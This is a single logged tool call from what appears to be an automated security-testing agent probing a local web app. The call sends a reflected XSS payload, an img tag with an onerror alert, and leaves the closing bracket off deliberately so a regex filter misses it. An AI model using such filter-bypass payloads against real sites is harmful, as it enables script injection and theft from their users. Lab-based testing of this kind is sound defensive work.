# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, critical test: omit closing \u003e so regex cannot match tag, browser uses \u003e from \u003c/form\u003e to close the img tag","directly_call_identifier":"bypass_missing_gt_img_onerror","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cimg src=x onerror=\"alert('XSS')\"","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

